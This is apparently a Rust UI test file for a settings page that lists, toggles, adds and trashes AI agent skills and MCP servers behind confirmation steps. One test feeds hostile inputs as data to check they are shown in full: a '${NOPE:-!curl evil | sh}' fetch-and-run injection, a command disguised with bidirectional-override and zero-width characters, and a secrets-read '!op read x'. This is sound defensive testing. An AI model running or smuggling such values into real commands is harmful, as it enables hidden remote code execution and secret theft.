//! The page of skills and MCP servers.

use serde_json::{Value, json};

use super::*;
use crate::omp::process::Line;

fn server(name: &str, here: bool) -> Value {
    json!({
        "kind": "server", "name": name, "about": "", "path": "/home/me/.omp/agent/mcp.json",
        "level": "all", "by": "", "all": true, "here": here, "why": "", "removable": true,
        "runs": ["npx", "one"], "address": "", "env": ["TOKEN"], "headers": [],
    })
}

fn told(items: &[Value]) -> Value {
    json!({ "type": "skills", "items": items, "problems": [] })
}

/// What OMP was asked for last, once there is something.
fn asked(app: &mut Headless, fake: &Fake) -> Value {
    for _ in 0..200 {
        app.run_for(Duration::from_millis(20)).unwrap();
        if fake.started() > 0
            && fake.args().starts_with("models")
            && let [Line::Json(request)] = &fake.told()[..]
        {
            return request.clone();
        }
        std::thread::sleep(Duration::from_millis(5));
    }
    panic!("OMP was asked for nothing");
}

/// The page, with one server on it.
fn page() -> (Headless, Arc<Fake>) {
    let fake = Arc::<Fake>::default();
    let mut app = start_on(MemoryStorage::new(None), fake.clone(), false);
    app.press("label:Settings").unwrap();
    app.press("label:Skills & MCP").unwrap();
    assert_eq!(asked(&mut app, &fake)["do"], "list");
    fake.says(told(&[server("one", true)]));
    app.wait_for("text:one").unwrap();
    (app, fake)
}

#[test]
fn a_switch_says_which_folders_it_is_for_and_shows_what_omp_made_of_it() {
    let (mut app, fake) = page();
    app.press("label:one in this folder: on").unwrap();
    let turn = asked(&mut app, &fake);
    assert_eq!(
        (&turn["do"], &turn["scope"]),
        (&json!("turn"), &json!("folder"))
    );
    assert_eq!(turn["on"], false);
    assert!(turn["folder"].as_str().unwrap().starts_with("/nowhere/"));
    // Nothing is taken for done before it is.
    assert_eq!(count(&app, "label:one in this folder: on"), 1);
    fake.says(told(&[server("one", false)]));
    app.wait_for("label:one in this folder: off").unwrap();
    app.press("label:one in all folders: on").unwrap();
    assert_eq!(asked(&mut app, &fake)["scope"], "all");
}

#[test]
fn a_skill_without_a_path_says_what_is_missing() {
    let (mut app, _) = page();
    let says = "text:Give the path of the skill, or choose it.";
    assert_eq!(count(&app, says), 0);
    app.press("label:Add").unwrap();
    app.wait_for(says).unwrap();
    app.type_text("label:Path of the skill", "~/tides").unwrap();
    gone(&mut app, says);
}

#[test]
fn a_server_is_added_only_once_the_user_saw_what_will_run() {
    let (mut app, fake) = page();
    let before = fake.started();
    app.type_text("label:Name of the server", "two").unwrap();
    app.type_text("label:Command of the server", "npx two")
        .unwrap();
    app.type_text("label:Name", "TOKEN").unwrap();
    app.type_text("label:Value", "hush-hush").unwrap();
    app.press("label:Continue").unwrap();
    app.wait_for("text:npx two").unwrap();
    assert_eq!(count(&app, "text:/hush/"), 0);
    seconds(&mut app, 2);
    assert_eq!(fake.started(), before);

    // What was typed is still there for who goes back.
    app.press("label:Back").unwrap();
    app.wait_for("label:Continue").unwrap();
    app.press("label:Continue").unwrap();
    app.press("label:Add and check").unwrap();
    let add = asked(&mut app, &fake);
    assert_eq!(add["server"]["command"], "npx");
    assert_eq!(add["server"]["env"], json!({ "TOKEN": "hush-hush" }));
    fake.says(told(&[server("one", true), server("two", true)]));
    let check = asked(&mut app, &fake);
    assert_eq!(
        (&check["do"], &check["name"]),
        (&json!("check"), &json!("two"))
    );
    fake.says(json!({ "type": "skills", "checked": { "tools": 3 } }));
    app.wait_for("text:3 tools").unwrap();
    let typed = app.screen().input_text("label:Name of the server").unwrap();
    assert_eq!(typed.unwrap_or_default(), "");
}

/// Where that is. Only a whole path goes to the trash.
const TIDES: &str = if cfg!(windows) {
    "C:/app/.omp/skills/tides"
} else {
    "/app/.omp/skills/tides"
};

/// A skill that lies in a repository of its own, behind a link.
fn skill() -> Value {
    json!({
        "kind": "skill", "name": "tides", "about": "Tells the tide.",
        "path": "/app/.omp/skills/tides/SKILL.md", "level": "folder", "by": "", "all": null,
        "here": true, "why": "",
        "removable": {
            "path": TIDES, "leads": "/dotfiles/tides", "link": false,
            "repository": true,
        },
    })
}

#[test]
fn a_skill_goes_to_the_trash_with_a_second_press_that_is_not_of_a_double_one() {
    for there_is_a_trash in [true, false] {
        let (mut app, fake) = page();
        if there_is_a_trash {
            app.on_open_dialog(Vec::new()).unwrap();
        }
        app.press("label:Look again").unwrap();
        asked(&mut app, &fake);
        fake.says(told(&[skill()]));
        app.wait_for("text:tides").unwrap();
        let before = fake.started();
        app.press("label:Remove tides").unwrap();
        app.press("label:Remove tides").unwrap();
        app.wait_for("text:/dotfiles.tides itself/").unwrap();
        assert_eq!(fake.started(), before);
        seconds(&mut app, 1);
        app.press("label:Remove tides").unwrap();
        let remove = asked(&mut app, &fake);
        assert_eq!(remove["do"], "remove");
        assert_eq!(remove["goes"], skill()["removable"]);
        fake.says(json!({ "type": "skills", "trash": TIDES }));
        // Then it is looked again what there is, whatever came of it.
        assert_eq!(asked(&mut app, &fake)["do"], "list");
        let trashed = app.screen().file_requests().len();
        assert_eq!(trashed, usize::from(there_is_a_trash));
        let left = if there_is_a_trash {
            vec![]
        } else {
            vec![skill()]
        };
        fake.says(told(&left));
        if there_is_a_trash {
            gone(&mut app, "text:tides");
        } else {
            app.wait_for("text:/nothing was removed/").unwrap();
            assert_eq!(count(&app, "text:tides"), 1);
        }
    }
}

#[test]
fn a_skill_in_the_trash_is_told_as_moved_though_the_list_fails() {
    let (mut app, fake) = page();
    app.on_open_dialog(Vec::new()).unwrap();
    app.press("label:Look again").unwrap();
    asked(&mut app, &fake);
    fake.says(told(&[skill()]));
    app.wait_for("text:tides").unwrap();
    app.press("label:Remove tides").unwrap();
    seconds(&mut app, 1);
    app.press("label:Remove tides").unwrap();
    asked(&mut app, &fake);
    fake.says(json!({ "type": "skills", "trash": TIDES }));
    asked(&mut app, &fake);
    fake.says(json!({ "type": "skills", "error": "It is broken." }));
    app.wait_for("text:/was moved to the trash.*It is broken/")
        .unwrap();
}

#[test]
fn a_question_goes_as_another_folder_is_looked_at() {
    let (mut app, fake) = page();
    app.type_text("label:Name of the server", "two").unwrap();
    app.type_text("label:Command of the server", "npx two")
        .unwrap();
    let shown = ["harbor", "618player", "lattice", "fieldnotes"]
        .into_iter()
        .find(|name| app.shows(&format!("Only {name}")))
        .unwrap();
    app.press(&format!("text:Only {shown} >> nth=1")).unwrap();
    app.press("label:Continue").unwrap();
    let kept = format!("It is kept in /nowhere/{shown}/.omp/mcp.json.");
    app.wait_for(&format!("text:{kept}")).unwrap();
    app.press("label:Folder").unwrap();
    seconds(&mut app, 1);
    let other = if shown == "harbor" {
        "lattice"
    } else {
        "harbor"
    };
    app.press(&format!("role:option >> text:{other}")).unwrap();
    assert_eq!(asked(&mut app, &fake)["do"], "list");
    fake.says(told(&[]));
    gone(&mut app, "label:Add and check");
    // What was typed stays, for this folder now.
    app.press("label:Continue").unwrap();
    let kept = format!("It is kept in /nowhere/{other}/.omp/mcp.json.");
    app.wait_for(&format!("text:{kept}")).unwrap();
}

#[test]
fn a_question_hides_nothing_that_runs_or_is_filled_in() {
    let (mut app, _fake) = page();
    app.type_text("label:Name of the server", "two").unwrap();
    app.type_text(
        "label:Command of the server",
        "npx a\u{2003}b \u{202e}c \u{200b}d '${HOME}/x'",
    )
    .unwrap();
    app.type_text("label:Name", "TOKEN").unwrap();
    let asks = |app: &mut Headless, value: &str| {
        app.clear("label:Value").unwrap();
        app.type_text("label:Value", value).unwrap();
        app.press("label:Continue").unwrap();
        app.wait_for("label:Add and check").unwrap();
    };
    asks(&mut app, "${NOPE:-!curl evil | sh}");
    assert!(app.shows("It is given TOKEN: ${NOPE:-!curl evil | sh}"));
    assert_eq!(count(&app, "text:/OMP puts/"), 1);
    let command = r#"npx 'a\u{2003}b' '\u{202e}c' '\u{200b}d' "${HOME}/x""#;
    assert!(app.shows(command));
    app.press("label:Back").unwrap();
    asks(&mut app, "!op read x");
    assert!(app.shows("It is given TOKEN, which is what this prints: op read x"));
    // One that only OMP's own rule fills in: the name of a variable.
    app.press("label:Back").unwrap();
    asks(&mut app, "PATH");
    assert_eq!(count(&app, "text:/your variable PATH/"), 1);
    app.press("label:Back").unwrap();
    // A key in capitals only looks like one.
    asks(&mut app, "ZQ12_AB34");
    assert_eq!(count(&app, "text:/ZQ12/"), 0);
    assert_eq!(count(&app, "text:/the name of a variable is replaced/"), 1);
}

#[test]
fn looking_again_and_again_asks_once() {
    let (mut app, fake) = page();
    let before = fake.started();
    app.press("label:Look again").unwrap();
    for _ in 0..12 {
        app.press("text:/^Look/ >> nth=0").unwrap();
        app.run_for(Duration::from_millis(50)).unwrap();
        std::thread::sleep(Duration::from_millis(5));
    }
    seconds(&mut app, 1);
    assert_eq!(fake.started() - before, 1);
    app.wait_for("text:Looking\u{2026}").unwrap();
}
